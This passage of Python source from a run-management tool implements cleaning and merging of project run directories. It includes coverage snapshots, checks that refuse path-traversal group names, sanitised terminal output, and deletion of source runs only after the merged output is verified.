        sources_plan = execute_sources_sweep(
            project, sources_plan, plan["delete_dirs"],
            output_path=project.output_path)
        for name in sources_plan.get("skipped_referenced", []):
            print("  Skipped (re-referenced since plan): _sources/"
                  f"{sanitise_for_terminal(name, max_len=120)}")
        for name in sources_plan["deleted"]:
            print(_red("  Swept: _sources/"
                       f"{sanitise_for_terminal(name, max_len=120)}"))
    swept_note = ""
    if sources_plan["deleted"]:
        swept_note = (
            f", {len(sources_plan['deleted'])} _sources extraction(s) "
            f"swept ({sources_plan['freed_bytes'] / 1024 / 1024:.1f}MB)")
    print(f"Done. {len(plan['deleted'])} runs deleted "
          f"({freed_mb:.1f}MB freed){swept_note}")
    return 0


def _classify_clean_coverage(project, plan):
    """Read-only: per to-be-deleted run, classify the coverage consequence
    (duplicate / sole-clean / sole-source-findings). Best-effort — a coverage
    hiccup must never block a clean. Returns [] when there's no inventory."""
    try:
        from core.coverage.clean import classify_removal
        from core.inventory import read_checklist

        checklist = read_checklist(Path(project.output_dir))
        victims = plan.get("delete_dirs", [])
        if not checklist or not victims:
            return []
        victim_set = set(victims)
        survivors = [d for d in project.get_run_dirs(sweep=False)
                     if d not in victim_set]
        return [classify_removal(v, survivors) for v in victims]
    except Exception as exc:  # noqa: BLE001 — must never block a clean
        import logging as _logging
        _logging.getLogger(__name__).warning(
            "clean consequence computation failed: %s", exc,
        )
        return []


def _apply_clean_coverage(project, plan, consequences) -> None:
    """Snapshot to-be-deleted runs' coverage into the durable project
    ``coverage.json`` (and flip sole-source findings to found_then_lost)
    before the dirs are removed. Best-effort — never blocks the clean."""
    if not consequences:
        return
    try:
        from core.coverage.clean import apply_removal
        from core.coverage.store import CoverageStore, coverage_store_lock
        from core.inventory import read_checklist

        checklist = read_checklist(Path(project.output_dir))
        if not checklist:
            return
        cov_path = Path(project.output_dir) / "coverage.json"
        # Lock the whole read-modify-write: a run completing mid-clean snapshots
        # into the same coverage.json (see _snapshot_run_coverage).
        with coverage_store_lock(cov_path):
            store = CoverageStore(cov_path)
            for victim, cons in zip(plan.get("delete_dirs", []), consequences, strict=True):
                apply_removal(store, victim, checklist, cons)
            store.save()
    except Exception as e:  # noqa: BLE001 — must never block a clean
        print(_red(f"  (coverage snapshot skipped: {sanitise_for_terminal(str(e), max_len=300)})"))


def _do_merge(project, merge_type, yes) -> int:
    """Publish complete merged runs before reclaiming unchanged sources."""
    from datetime import datetime, timezone

    from core.atomic_fs import publish_new_directory
    from core.json import save_json
    from core.run.metadata import RUN_METADATA_FILE
    from core.run.scratch import scratch_dir

    from .clean import _directory_identity, execute_clean, split_live_runs
    from .merge import merge_runs

    groups = project.get_run_dirs_by_type()

    # `command` is child-writable run metadata restored verbatim
    # (see core/project/report.py) and it becomes both the merged
    # directory's name prefix AND terminal output.  Enforce the same
    # direct-child-NAME contract remove/move already carry — a
    # separator-bearing value ("../victim", "/home/user/.config")
    # re-anchors the Path join and lets two planted markers steer the
    # merge (and the source-run rmtree) outside the project — and
    # keep raw bytes off the terminal.
    # Leading "." / "_" are unsafe too: the merged dir would be named
    # ".x-<ts>", which _list_run_dirs skips FOREVER while the source
    # runs are rmtree'd on success — merged data invisible to
    # status/findings/report/export. Length-capped so an
    # over-NAME_MAX or NUL-bearing cmd_type refuses here instead of
    # escaping as an uncaught OSError from the mkdir.
    unsafe = {
        k for k in groups
        if not k or os.sep in k or (os.altsep and os.altsep in k)
        or k in (".", "..")
        or k.startswith((".", "_"))
        or "\x00" in k
        or len(k) > 64
    }
    failed = bool(unsafe) if merge_type == "all" else merge_type in unsafe
    for k in sorted(unsafe):
        shown = sanitise_for_terminal(k, max_len=120)
        print(f"  refusing to merge group with unsafe command type "
              f"{shown!r} (run metadata is child-writable; "
              "expected a plain name)")
    groups = {
        k: v for k, v in groups.items() if k not in unsafe
    }

    if merge_type != "all":
        groups = {k: v for k, v in groups.items() if k == merge_type}

    # Never merge (then delete) a live run — its directory is still
    # being written by an in-flight worker.
    filtered = {}
    for cmd_type, dirs in groups.items():
        rest, live = split_live_runs(dirs)
        for d in live:
            shown = sanitise_for_terminal(cmd_type, max_len=120)
            # d.name can carry adopted/imported directory names —
            # same keep-raw-bytes-off-the-terminal contract as the
            # sibling merge prints.
            print(f"  {shown}: skipped (still running): "
                  f"{sanitise_for_terminal(d.name, max_len=120)}")
        filtered[cmd_type] = rest
    groups = filtered

    # Filter to groups that actually have something to merge
    mergeable = {k: v for k, v in groups.items() if len(v) >= 2}

    if not mergeable:
        print("Nothing to merge.")
        return int(failed)

    # Pin the actual source directories before confirmation/copying. A
    # replacement under the same name must never become a cleanup victim.
    root = project.output_path.resolve()
    source_identities = {}
    for cmd_type, dirs in list(mergeable.items()):
        valid = True
        for directory in dirs:
            path = Path(directory)
            identity = _directory_identity(path)
            if path.parent.resolve() != root or identity is None:
                valid = False
                break
            source_identities[path] = identity
        if not valid:
            print(f"  {sanitise_for_terminal(cmd_type, max_len=120)}: "
                  "merge refused — source is not a direct run directory")
            failed = True
            del mergeable[cmd_type]
    if not mergeable:
        return 1

    # Show plan
    for cmd_type, dirs in mergeable.items():
        print(f"  {sanitise_for_terminal(cmd_type, max_len=120)}: "
              f"{len(dirs)} runs → 1")

    if not yes and not _confirm("\nProceed? [y/N] "):
        print("Cancelled.")
        return 1

    groups = mergeable

    for cmd_type, dirs in groups.items():
        shown_type = sanitise_for_terminal(cmd_type, max_len=120)
        # Collision-prevention via unique_run_suffix — see core/run/output.py.
        merged_dir = project.output_path / f"{cmd_type}-{unique_run_suffix('-')}"

        phase = "merge"
        published = False
        try:
            # Keep potentially large copies on the project filesystem. Only
            # a complete run (including metadata) gets a visible run name.
            with scratch_dir(".raptor-merge-", dir=root, keepalive=True) as workspace:
                staged = workspace / "merged"
                # Groups are newest-first; the fold takes oldest-first.
                stats = merge_runs(list(reversed(dirs)), staged)
                phase = "metadata"
                save_json(staged / RUN_METADATA_FILE, {
                    "version": 1,
                    "command": cmd_type,
                    "timestamp": datetime.now(timezone.utc).isoformat(),
                    "status": "completed",
                    "project": project.name,
                    "project_source": "merged",
                    "target_path": project.target,
                    "extra": {"merged_from": len(dirs), "unique_findings": stats["unique_findings"]},
                })
                merged_identity = _directory_identity(staged)
                phase = "publication"
                publish_new_directory(staged, merged_dir)
                published = True
            # Freeze the published path, never the temporary workspace name.
            from core.run.pin import freeze_run_pin
            phase = "pin"
            freeze_run_pin(merged_dir, project.name, "merged")
        except Exception as e:  # noqa: BLE001 — abort delete, keep sources
            failed = True
            print(f"  {shown_type}: {phase} failed — {sanitise_for_terminal(str(e), max_len=300)}")
            if published:
                print(f"  {shown_type}: source runs PRESERVED (merged output left at "
                      f"{sanitise_for_terminal(str(merged_dir), max_len=500)})")
            else:
                print("  Source runs preserved.")
            continue

        # Reuse clean's containment, registry, identity, liveness and
        # permission-repair checks. One plan per source keeps a failed
        # removal from preventing reclamation of the remaining duplicates.
        def require_merged_output(_source):
            if merged_identity is None or _directory_identity(merged_dir) != merged_identity:
                raise OSError("merged output changed; source runs preserved")

        failed_deletes = []
        for d in dirs:
            if merged_identity is None or _directory_identity(merged_dir) != merged_identity:
                failed = True
                print(f"  {shown_type}: skipped delete — merged output changed; source runs preserved")
                break
            path = Path(d)
            plan = {"delete_dirs": [path],
                    "_delete_meta": {str(path): source_identities[path]}}
            try:
                execute_clean(plan, output_path=root, before_delete=require_merged_output)
            except Exception as e:  # noqa: BLE001 — continue past one failure
                failed_deletes.append(
                    f"{sanitise_for_terminal(path.name, max_len=120)}: "
                    f"{sanitise_for_terminal(str(e), max_len=300)}")
                continue
            if plan.get("skipped_live"):
                print(f"  {shown_type}: skipped delete (resumed while merging): "
                      f"{sanitise_for_terminal(path.name, max_len=120)}")
            elif plan.get("skipped_changed"):
                print(f"  {shown_type}: skipped delete (source directory changed): "
                      f"{sanitise_for_terminal(path.name, max_len=120)}")
        if failed_deletes:
            failed = True
        for msg in failed_deletes:
            print(f"  {shown_type}: warning — failed to delete {msg}")

        # Documented convention (merge.py `_finding_key`): "N findings
        # (M vulns)". Pre-fix the override relabelled the LOGICAL-vuln
        # count as "findings" whenever the counts differed — exactly
        # the case where the distinction matters.
        vuln_count = stats.get("unique_vulns", stats["unique_findings"])
        findings_label = f"{stats['unique_findings']} findings"
        if vuln_count != stats["unique_findings"]:
            findings_label = (
                f"{stats['unique_findings']} findings ({vuln_count} vulns)"
            )
        print(f"  {shown_type}: merged {stats['runs_merged']} runs ({findings_label})")
    return int(failed)
